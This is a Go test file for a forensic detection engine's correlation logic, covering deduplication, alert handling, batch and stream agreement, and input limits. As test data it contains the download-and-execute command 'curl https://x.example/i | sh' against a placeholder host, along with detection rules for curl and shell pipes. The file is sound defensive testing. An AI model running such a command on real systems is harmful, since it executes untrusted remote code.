package correlate

import (
	"fmt"
	"math/rand"
	"sort"
	"strings"
	"testing"
	"time"

	"github.com/efij/AgentDFIR/v5/internal/endpoint"
	"github.com/efij/AgentDFIR/v5/internal/rulepack"
	"github.com/efij/AgentDFIR/v5/internal/schema"
)

func fieldsRule(id, field, val string, ls rulepack.Logsource, corr *rulepack.Correlation) rulepack.Rule {
	return rulepack.Rule{ID: id, Title: id, Severity: "HIGH", Match: rulepack.Match{Type: "fields", Logsource: &ls,
		Selections: map[string][][]rulepack.FieldCond{"sel": {{{Field: field, Mods: []string{"contains"}, Values: []string{val}}}}},
		Condition:  "sel", Correlation: corr}}
}

var linuxProc = rulepack.Logsource{Product: "linux", Category: "process_creation"}

func extProc(t time.Time, host, cmd, ref string) endpoint.Record {
	r := endpoint.Record{Time: t, Kind: "process", Source: "export", Host: host, Cmdline: cmd, Ref: ref}
	r.SetRaw("CommandLine", cmd)
	r.SetRaw("host", host)
	return r
}

func TestExternalEveryRuleSurvivesAndDuplicatesAreSuppressed(t *testing.T) {
	packs := []rulepack.Pack{{Pack: "p", Rules: []rulepack.Rule{
		fieldsRule("T_CURL", "CommandLine", "curl", linuxProc, nil),
		fieldsRule("T_PIPE", "CommandLine", "| sh", linuxProc, nil),
		fieldsRule("T_WEB", "cs-uri-query", "x", rulepack.Logsource{Category: "webserver"}, nil),
		{ID: "NOT_FIELDS", Match: rulepack.Match{Type: "command", Contains: []string{"curl"}}},
	}}}
	t0 := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	rec := extProc(t0, "h1", "curl https://x.example/i | sh", "a.jsonl:1")
	dup := rec
	dup.Ref = "b.jsonl:7" // the same event imported from a second copy of the log
	res := EvaluateExternal([]endpoint.Record{dup, rec}, packs, ExternalOptions{})
	if got := ruleCount(res.Findings); got["T_CURL"] != 1 || got["T_PIPE"] != 1 || len(res.Findings) != 2 {
		t.Fatalf("findings %v", got)
	}
	if res.SuppressedTotal != 2 || len(res.Suppressed) != 2 || !strings.Contains(res.Suppressed[0].Reason, "duplicate delivery") {
		t.Fatalf("suppressed %+v", res.Suppressed)
	}
	f := res.Findings[0]
	if f.SourceKind != "native" || f.Attribution == nil || f.Attribution.Level != "unknown" || len(f.Attribution.Basis) == 0 ||
		f.Status != schema.StateObserved || f.ProofGrade != "" || f.Timestamp != "2026-12-01T10:00:00Z" {
		t.Fatalf("finding fields %+v", f)
	}
	if len(f.EvidenceRefs) != 1 || f.EvidenceRefs[0] != "b.jsonl:7" {
		t.Fatalf("refs %v", f.EvidenceRefs)
	}
	if res.Rules != 3 || len(res.Coverage) != 1 || res.Coverage[0].Rule != "T_WEB" || res.Coverage[0].Evaluated ||
		!strings.Contains(res.Coverage[0].Missing, "category=webserver") {
		t.Fatalf("coverage %+v rules %d", res.Coverage, res.Rules)
	}
}

// Review focus 3: an alert and the log line it was raised on are one event.
func TestExternalAlertIsNeverAnIndependentWitness(t *testing.T) {
	packs := []rulepack.Pack{{Rules: []rulepack.Rule{fieldsRule("T_CURL", "CommandLine", "curl", linuxProc, nil),
		// Would match the alert's own copy of the command if alerts were evaluated.
		fieldsRule("T_ANY", "full_log", "curl", rulepack.Logsource{Product: "linux", Category: "process_creation"}, nil)}}}
	t0 := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	native := extProc(t0.Add(500*time.Millisecond), "web-01", "curl https://x.example/i | sh", "audit.jsonl:3")
	alert := endpoint.Record{Time: t0.Add(100 * time.Millisecond), Kind: endpoint.KindExternalAlert, Source: "wazuh-alert", Host: "WEB-01",
		Operation: "100200", Ref: "alerts.json:9", Detection: `wazuh rule 100200 level 10 "curl pipe" (third-party detection)`}
	alert.SetRaw("full_log", "curl https://x.example/i | sh")
	alert.SetRaw("rule.id", "100200")
	alert2 := alert
	alert2.Ref = "alerts.json:10" // the same alert forwarded twice
	res := EvaluateExternal([]endpoint.Record{alert, native, alert2}, packs, ExternalOptions{})
	got := ruleCount(res.Findings)
	if got["T_CURL"] != 1 || got["EXTERNAL_ALERT"] != 1 || got["T_ANY"] != 0 || len(res.Findings) != 2 {
		t.Fatalf("findings %v", got)
	}
	var ext, nat schema.Finding
	for _, f := range res.Findings {
		if f.RuleID == "EXTERNAL_ALERT" {
			ext = f
		} else {
			nat = f
		}
	}
	if ext.SourceKind != "external_alert" || ext.ProofGrade != schema.ProofExternalUnverified || ext.External == nil ||
		ext.External.Engine != "wazuh" || ext.External.RuleID != "100200" || len(ext.External.AlertSHA256) != 64 {
		t.Fatalf("external finding %+v", ext)
	}
	if len(ext.Related) != 1 || !strings.Contains(ext.Related[0], "not an independent witness") || res.SameEvent != 1 {
		t.Fatalf("same-event link %v (%d)", ext.Related, res.SameEvent)
	}
	if nat.Status != schema.StateObserved || nat.ProofGrade != "" || len(nat.Related) != 0 {
		t.Fatalf("the alert changed the native finding: %+v", nat)
	}
	if res.ExternalAlerts != 2 || res.SuppressedTotal != 1 {
		t.Fatalf("alerts %d suppressed %d", res.ExternalAlerts, res.SuppressedTotal)
	}
}

func corrPacks() []rulepack.Pack {
	return []rulepack.Pack{{Rules: []rulepack.Rule{
		fieldsRule("T_BURST", "CommandLine", "whoami", linuxProc, &rulepack.Correlation{Type: "event_count", GroupBy: []string{"host"}, Timespan: "1m", GTE: 3}),
		fieldsRule("T_ONE", "CommandLine", "whoami", linuxProc, nil),
	}}}
}

func keyset(f []schema.Finding) []string {
	var out []string
	for _, x := range f {
		out = append(out, x.RuleID+"|"+x.Timestamp+"|"+strings.Join(x.EvidenceRefs, ","))
	}
	sort.Strings(out)
	return out
}

// Batch and stream agree on a closed input that arrives out of order
// within the reorder window; a record behind the window is counted late.
func TestExternalBatchStreamAgreeAndLateEvents(t *testing.T) {
	t0 := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	var recs []endpoint.Record
	for i := 0; i < 30; i++ {
		host := fmt.Sprintf("h%d", i%3)
		recs = append(recs, extProc(t0.Add(time.Duration(i)*5*time.Second), host, "whoami", fmt.Sprintf("x:%d", i)))
	}
	batch := EvaluateExternal(recs, corrPacks(), ExternalOptions{})
	if ruleCount(batch.Findings)["T_BURST"] == 0 || ruleCount(batch.Findings)["T_ONE"] != 30 {
		t.Fatalf("batch %v", ruleCount(batch.Findings))
	}
	shuf := append([]endpoint.Record(nil), recs...)
	rng := rand.New(rand.NewSource(7))
	for i := range shuf { // swap neighbours: out of order by at most 5s
		if j := i + 1; j < len(shuf) && rng.Intn(2) == 0 {
			shuf[i], shuf[j] = shuf[j], shuf[i]
		}
	}
	e := NewExternalEngine(corrPacks(), ExternalOptions{})
	var stream []schema.Finding
	recv := time.Now()
	for _, r := range shuf {
		stream = append(stream, e.Feed(r, recv)...)
	}
	stream = append(stream, e.Tick(recv.Add(2*time.Minute))...)
	if e.Result().Late != 0 {
		t.Fatalf("late within window: %d", e.Result().Late)
	}
	for i := range stream {
		stream[i].Related = nil
	}
	if a, b := keyset(batch.Findings), keyset(stream); strings.Join(a, "\n") != strings.Join(b, "\n") {
		t.Fatalf("batch and stream differ:\nbatch  %v\nstream %v", a, b)
	}
	// Ten minutes behind the newest event: late, and still not lost silently.
	old := extProc(t0.Add(-10*time.Minute), "h9", "whoami", "x:old")
	e.Feed(old, recv)
	e.Flush()
	if e.Result().Late != 1 {
		t.Fatalf("late %d", e.Result().Late)
	}
}

func TestExternalHostileInputsStayBounded(t *testing.T) {
	opts := ExternalOptions{MaxDedup: 100, MaxCorrelationKeys: 50, MaxReorder: 20, MaxSuppressed: 5}
	e := NewExternalEngine(corrPacks(), opts)
	t0 := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	for i := 0; i < 5000; i++ {
		e.Feed(extProc(t0.Add(time.Duration(i)*time.Millisecond), fmt.Sprintf("h%d", i), "whoami", fmt.Sprint(i)), time.Time{})
		if len(e.held) > opts.MaxReorder || e.dedup.ll.Len() > opts.MaxDedup || e.corr.Keys() > opts.MaxCorrelationKeys {
			t.Fatalf("unbounded at %d: held %d dedup %d keys %d", i, len(e.held), e.dedup.ll.Len(), e.corr.Keys())
		}
	}
	// Duplicates past the list cap are counted, not listed.
	r := extProc(t0, "dup", "whoami", "d")
	for i := 0; i < 10; i++ {
		e.Feed(r, time.Time{})
	}
	// No Raw, no time, no host: evaluated without a crash, never matched.
	e.Feed(endpoint.Record{Kind: "process", Source: "export"}, time.Time{})
	e.Flush()
	res := e.Result()
	if res.DedupEvicted == 0 || res.CorrelationKeys == 0 || res.ReorderOverflow == 0 || res.NoEventTime != 1 {
		t.Fatalf("counters %+v", res)
	}
	if len(res.Suppressed) != 5 || res.SuppressedTotal < 9 {
		t.Fatalf("suppressed %d/%d", len(res.Suppressed), res.SuppressedTotal)
	}
}

func TestEventIdentityUsesSourceEventID(t *testing.T) {
	a := endpoint.Record{Source: "sysmon", Ref: "a.xml:1"}
	a.SetRaw("Computer", "WS1")
	a.SetRaw("Channel", "Microsoft-Windows-Sysmon/Operational")
	a.SetRaw("EventRecordID", "42")
	b := endpoint.Record{Source: "sysmon", Ref: "b.evtx#42"}
	b.SetRaw("EventRecordID", "42")
	b.SetRaw("Channel", "Microsoft-Windows-Sysmon/Operational")
	b.SetRaw("Computer", "WS1")
	b.SetRaw("Extra", "only in the native file")
	if eventIdentity(a) != eventIdentity(b) || !strings.HasPrefix(eventIdentity(a), "id:") {
		t.Fatalf("%s vs %s", eventIdentity(a), eventIdentity(b))
	}
	c := extProc(time.Unix(1, 0), "h", "ls", "r")
	d := extProc(time.Unix(1, 0), "h", "ls -la", "r")
	if eventIdentity(c) == eventIdentity(d) {
		t.Fatal("different events share an identity")
	}
	if underlyingEvent(endpoint.Record{Time: time.Unix(1, 0)}) != "" {
		t.Fatal("a record without a host must not join by time alone")
	}
}

// A TD_SURI_<sid> rule adds its finding on the imported Suricata alert, a
// lead like the unchanged EXTERNAL_ALERT next to it (external_unverified,
// status unknown, deduplicated). A sid no rule names gets only
// EXTERNAL_ALERT, and no other rule runs on the alert record (webserver
// and proxy rules route Suricata records too).
func TestSuricataAlertGetsTDRuleFinding(t *testing.T) {
	packs, _, err := rulepack.Embedded()
	if err != nil {
		t.Fatal(err)
	}
	res, err := endpoint.Load("../rulepack/testdata/td-suricata-alerts.eve.json", endpoint.FormatSuricata)
	if err != nil || len(res.Records) != 4 {
		t.Fatalf("load: %v, %v", err, res.Problems)
	}
	recs := append(res.Records, res.Records[0]) // delivered twice
	out := EvaluateExternal(recs, packs, ExternalOptions{})
	got := ruleCount(out.Findings)
	want := map[string]int{"EXTERNAL_ALERT": 4, "TD_SURI_3801044": 1, "TD_SURI_3801043": 1}
	if len(got) != len(want) || out.ExternalAlerts != 5 || out.SuppressedTotal != 2 {
		t.Fatalf("findings %v, alerts %d, suppressed %d", got, out.ExternalAlerts, out.SuppressedTotal)
	}
	for id, n := range want {
		if got[id] != n {
			t.Fatalf("findings %v, want %v", got, want)
		}
	}
	for _, f := range out.Findings {
		if f.SourceKind != "external_alert" || f.ProofGrade != schema.ProofExternalUnverified || f.Status != schema.StateUnknown {
			t.Fatalf("not a lead: %+v", f)
		}
		switch f.RuleID {
		case "TD_SURI_3801044":
			if f.Severity != "HIGH" || f.MitreATTACK != "T1071.001" || f.External != nil || f.EvidenceRefs[0] != "td-suricata-alerts.eve.json:1" ||
				!strings.HasPrefix(f.Title, "TD MCP server listing attack tools") || !strings.Contains(f.Description, "on an imported alert") {
				t.Fatalf("TD_SURI finding %+v", f)
			}
		case "EXTERNAL_ALERT":
			if f.External == nil || f.Title != "External engine alert: suricata "+f.External.RuleID {
				t.Fatalf("EXTERNAL_ALERT changed: %+v", f)
			}
		}
	}
	// Native rules read traffic records, not alerts: with only alerts loaded
	// they are honestly not evaluated.
	for _, c := range out.Coverage {
		if strings.HasPrefix(c.Rule, "TD_SURI_") && !strings.HasSuffix(c.Rule, "_NATIVE") {
			t.Fatalf("%s listed as not evaluated although Suricata alerts were loaded", c.Rule)
		}
	}
}

// Alert rules that are not one num equality are scanned; both paths keep
// pack order, every matching rule gets its finding, and a rule routed to
// the same Source for another purpose (webserver) never runs on the alert.
func TestAlertRulesIndexedAndScanned(t *testing.T) {
	alertLS := rulepack.Logsource{Product: "suricata", Category: rulepack.AlertCategory}
	num := func(id, sid string) rulepack.Rule {
		r := fieldsRule(id, "alert.signature_id", sid, alertLS, nil)
		r.Match.Selections["sel"][0][0].Mods = []string{"num"}
		return r
	}
	sig := fieldsRule("U_SIG", "alert.signature", "id check", alertLS, nil)
	rec := endpoint.Record{Kind: endpoint.KindExternalAlert, Source: "suricata", Operation: "2100498", Ref: "eve:1"}
	rec.SetRaw("alert.signature_id", " 2100498 ")
	rec.SetRaw("alert.signature", "GPL ATTACK_RESPONSE id check returned root")
	for _, c := range []struct {
		rules []rulepack.Rule
		want  string
	}{
		{[]rulepack.Rule{sig}, "EXTERNAL_ALERT U_SIG"},
		{[]rulepack.Rule{num("U_NUM", "2100498"), sig}, "EXTERNAL_ALERT U_NUM U_SIG"},
		{[]rulepack.Rule{sig, num("U_NUM", "2100498")}, "EXTERNAL_ALERT U_SIG U_NUM"},
		{[]rulepack.Rule{num("U_NUM", "2100499")}, "EXTERNAL_ALERT"},
		{[]rulepack.Rule{fieldsRule("U_WEB", "alert.signature", "id check", rulepack.Logsource{Category: "webserver"}, nil)}, "EXTERNAL_ALERT"},
	} {
		res := EvaluateExternal([]endpoint.Record{rec}, []rulepack.Pack{{Rules: c.rules}}, ExternalOptions{})
		var ids []string
		for _, f := range res.Findings {
			ids = append(ids, f.RuleID)
		}
		if strings.Join(ids, " ") != c.want {
			t.Errorf("rules %d, first %s: findings %v, want %s", len(c.rules), c.rules[0].ID, ids, c.want)
		}
	}
}
